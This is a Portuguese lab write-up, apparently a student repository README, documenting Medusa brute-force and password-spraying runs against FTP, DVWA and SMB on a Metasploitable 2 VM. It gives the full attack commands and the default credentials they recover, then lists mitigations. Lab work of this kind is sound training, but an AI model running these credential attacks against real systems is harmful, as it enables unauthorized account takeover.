# Simulação de Ataques de Força Bruta com Medusa e Kali Linux

Este repositório documenta a realização de testes práticos de força bruta e *password spraying* em ambiente controlado (Kali Linux + Metasploitable 2), utilizando a ferramenta **Medusa** para auditoria de credenciais nos serviços **FTP**, **HTTP (DVWA)** e **SMB**.

> **Aviso:** Todos os testes foram realizados exclusivamente em ambiente de laboratório isolado (rede *host-only*), com fins educacionais.

---

## 1. Reconhecimento e Verificação de Conectividade

Antes de iniciar os testes de autenticação, foi verificada a conectividade com o host alvo (`192.168.56.102`) e realizada a enumeração de portas e serviços ativos:

```bash
ping -c 3 192.168.56.102
nmap -sV -p 21,22,80,445,139 192.168.56.102
```

**Serviços identificados:**
- **21/tcp (FTP):** vsftpd 2.3.4
- **22/tcp (SSH):** OpenSSH 4.7p1
- **80/tcp (HTTP):** Apache httpd 2.2.8
- **139/445/tcp (SMB):** Samba smbd 3.X - 4.X

---

## 2. Ataque de Força Bruta em FTP

Foram criadas *wordlists* simples de usuários (`users.txt`) e senhas (`pass.txt`) e executado o ataque com o módulo `ftp` do Medusa:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

**Resultado:** Foram encontradas credenciais válidas (`msfadmin:msfadmin` e `user:user`).  
**Validação:** O acesso foi confirmado conectando-se diretamente ao serviço via cliente FTP:

```bash
ftp 192.168.56.102
```

---

## 3. Ataque de Força Bruta em Formulário Web (DVWA)

Para o serviço HTTP, foi utilizado o módulo `http` do Medusa direcionado à página de login do **DVWA** (*Damn Vulnerable Web Application*):

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6
```

**Validação:** Após a identificação das credenciais, o acesso foi confirmado realizando o login diretamente pela interface web da aplicação.

---

## 4. Password Spraying em SMB

Para o serviço SMB, foram criadas listas específicas (`smb_users.txt` e `senhas_spray.txt`) e executado o ataque com o módulo `smbnt`:

```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Resultado:** A credencial `msfadmin:msfadmin` foi validada com sucesso (`ADMIN$ - Access Allowed`).  
**Validação:** Os compartilhamentos disponíveis foram listados utilizando o `smbclient`:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

---

## 5. Medidas de Mitigação Recomendadas

- **Política de senhas fortes:** Evitar senhas padrão, curtas ou previsíveis (como `msfadmin`, `123456` ou `user`).
- **Bloqueio e limitação de tentativas (*Rate Limiting*):** Configurar bloqueio temporário de conta ou atraso progressivo após múltiplas falhas de login.
- **Autenticação Multifator (MFA):** Adicionar uma camada extra de verificação sempre que possível.
- **Monitoramento e Logs:** Acompanhar tentativas repetidas de autenticação para identificar ataques automatizados rapidamente.
